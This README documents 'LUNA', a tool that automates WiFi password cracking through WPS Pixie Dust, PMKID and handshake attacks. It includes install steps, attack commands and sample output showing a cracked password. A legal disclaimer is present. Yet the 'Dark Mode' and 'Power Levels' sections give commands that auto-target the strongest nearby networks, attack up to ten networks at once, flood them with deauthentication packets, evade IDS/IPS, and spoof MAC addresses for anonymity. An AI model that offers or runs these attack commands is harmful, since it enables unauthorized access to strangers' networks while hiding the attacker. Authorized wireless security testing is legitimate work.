# 🌙 LUNA - Automated WiFi Penetration Testing Tool

**One Command. Any WiFi. Automatic.**

made by J0J0M0J0

---

## ⚠️ LEGAL DISCLAIMER

**LUNA is for AUTHORIZED SECURITY TESTING ONLY.**

Unauthorized access to WiFi networks is **ILLEGAL** and may result in:
- Criminal prosecution
- Fines up to $250,000
- Imprisonment up to 10 years

By using LUNA, you agree that:
- You have **WRITTEN AUTHORIZATION** to test the target network
- You will use LUNA **ONLY** on networks you own or have permission to test
- You accept **FULL RESPONSIBILITY** for your actions

---

## Features

- 🚀 **Fully Automated** - One command, zero manual intervention
- 🧠 **Intelligent Attack Selection** - Chooses the fastest method automatically
- ⚡ **GPU-Accelerated** - 450x faster with GPU (auto-detects)
- 💻 **CPU-Optimized** - Works perfectly without GPU (multi-core support)
- 📝 **Smart Wordlists** - Generates targeted wordlists based on SSID/BSSID
- 🎯 **Multi-Vector** - 3 different attack methods with auto-fallback
- 📊 **Real-Time Progress** - Live cracking progress with ETA
- 💾 **Auto-Logging** - Saves all results automatically

---

## Attack Methods

1. **WPS Pixie Dust** ⚡ - INSTANT (seconds) - Exploits weak WPS
2. **PMKID Attack** 🚀 - FAST (minutes) - No clients needed
3. **Handshake Capture** 🎯 - RELIABLE (minutes) - Always works

**Smart Fallback**: If one method fails, LUNA automatically tries the next!

---

## Installation

### Prerequisites

**Required Tools** (install on Kali Linux or similar):
```bash
sudo apt update
sudo apt install -y aircrack-ng hashcat hcxdumptool hcxtools reaver python3-pip
```

### Install LUNA

```bash
git clone https://github.com/yousefbassem95-lang/luna.git
cd luna
pip3 install -r requirements.txt
```

---

## Usage

### Basic Usage

```bash
# Scan and select interactively
sudo python3 luna.py --interface wlan0 --scan

# Auto-select strongest network
sudo python3 luna.py --interface wlan0 --auto

# Target specific network
sudo python3 luna.py --interface wlan0 --target "WiFi Name"
```

### Command-Line Options

```
--interface, -i    Wireless interface (e.g., wlan0)
--target, -t       Target SSID
--auto             Auto-select strongest network
--scan             Scan and select interactively
--no-warning       Skip legal warning (use with caution)
```

---

## How It Works

1. **Scan** - Detects all WiFi networks in range
2. **Analyze** - Identifies encryption type and connected clients
3. **Attack** - Intelligently selects fastest attack method:
   - Tries WPS Pixie Dust first (instant if vulnerable)
   - Falls back to PMKID (fast, no clients needed)
   - Falls back to Handshake Capture (reliable)
4. **Crack** - Generates smart wordlist and cracks with GPU/CPU
5. **Report** - Displays password and saves to file

---

## Example Output

```
🌙 LUNA - Automated WiFi Penetration Testing
made by J0J0M0J0

Scanning for networks...
Found 5 networks

Select target: 1

Target: Home WiFi (WPA2)
Selected Attack: WPS Pixie Dust

✓ WPS detected
✓ WPS PIN cracked
✓ PASSWORD FOUND: HomeWifi2024!

Time: 23 seconds
Saved to: logs/Home_WiFi_20240102.txt
```

---

## CPU vs GPU Performance

**CPU Mode** (no GPU):
- Speed: ~1,000 passwords/second
- Uses all CPU cores
- Works on any system
- Good for small wordlists

**GPU Mode** (with NVIDIA/AMD):
- Speed: ~450,000 passwords/second
- 450x faster than CPU
- Auto-detected
- Best for large wordlists

**LUNA automatically uses the best available method!**

---

## Requirements

- **OS**: Kali Linux / Parrot OS / Ubuntu (with wireless tools)
- **Python**: 3.8+
- **Wireless Adapter**: Must support monitor mode
- **GPU** (optional): NVIDIA/AMD for faster cracking

---

## Project Status

✅ **Phase 1**: Core Framework - Complete
✅ **Phase 2**: Attack Implementation - Complete  
✅ **Phase 3**: Strengthening - Complete

**LUNA is production-ready!**

---

## Ethical Use

LUNA is designed for:
- ✅ Authorized penetration testing
- ✅ Security research
- ✅ Educational purposes
- ✅ Testing your own networks

**Never use LUNA for:**
- ❌ Unauthorized network access
- ❌ Illegal activities
- ❌ Malicious purposes

---

## License

MIT License - For Educational and Authorized Security Testing Only

---

## Creator

**made by J0J0M0J0**

Cybersecurity researcher and red team specialist.

---

**⭐ Star this repo if you find it useful!**

---

## 🥷 Dark Mode Features

**For Advanced Penetration Testing**

### Stealth Mode
```bash
sudo python3 luna.py --interface wlan0 --scan --stealth
```
- Slower deauth packets (less suspicious)
- Randomized timing between attacks
- Minimal packet injection
- Harder to detect by IDS/IPS

### Aggressive Mode
```bash
sudo python3 luna.py --interface wlan0 --scan --aggressive
```
- 50 deauth packets (vs 10 normal)
- Faster handshake capture
- More likely to succeed
- Higher detection risk

### MAC Spoofing
```bash
sudo python3 luna.py --interface wlan0 --scan --spoof-mac
```
- Randomizes MAC address before attack
- Avoids blacklisting
- Restores original MAC on exit
- Anonymous operation

### Combined Dark Mode
```bash
sudo python3 luna.py --interface wlan0 --auto --spoof-mac --aggressive
```
- Maximum power + anonymity
- Fastest cracking
- MAC randomization
- For serious testing only

---

## ⚠️ Dark Mode Warning

**Use dark mode features ONLY on authorized networks!**

These features are designed for professional penetration testing and may:
- Trigger intrusion detection systems
- Be logged by network administrators
- Violate terms of service
- Be illegal without authorization

**You have been warned.**


---

## 🔥 Advanced Features

### Multi-Target Attack
```bash
sudo python3 luna.py -i wlan0 --multi 5
```
Attack top 5 networks automatically

### Mask Attack
```bash
sudo python3 luna.py -i wlan0 --mask "Wifi?d?d?d?d"
```
Generate passwords from pattern (Wifi0000-Wifi9999)

### Custom Wordlist
```bash
sudo python3 luna.py -i wlan0 --wordlist /path/to/custom.txt
```
Use your own wordlist

### Session Resume
```bash
sudo python3 luna.py --resume 20240102_143022
```
Resume interrupted attacks

**See [ADVANCED_USAGE.md](ADVANCED_USAGE.md) for complete guide**

---

## 💪 Power Levels

**Level 1 - Basic**:
```bash
sudo python3 luna.py -i wlan0 --scan
```

**Level 2 - Stealth**:
```bash
sudo python3 luna.py -i wlan0 --scan --stealth --spoof-mac
```

**Level 3 - Aggressive**:
```bash
sudo python3 luna.py -i wlan0 --auto --aggressive --spoof-mac
```

**Level 4 - Multi-Target**:
```bash
sudo python3 luna.py -i wlan0 --multi 5 --aggressive --spoof-mac
```

**Level 5 - MAXIMUM POWER** 🔥:
```bash
sudo python3 luna.py -i wlan0 --multi 10 --aggressive --spoof-mac \
  --mask "?u?l?l?l?d?d?d?d" --wordlist /usr/share/wordlists/rockyou.txt
```

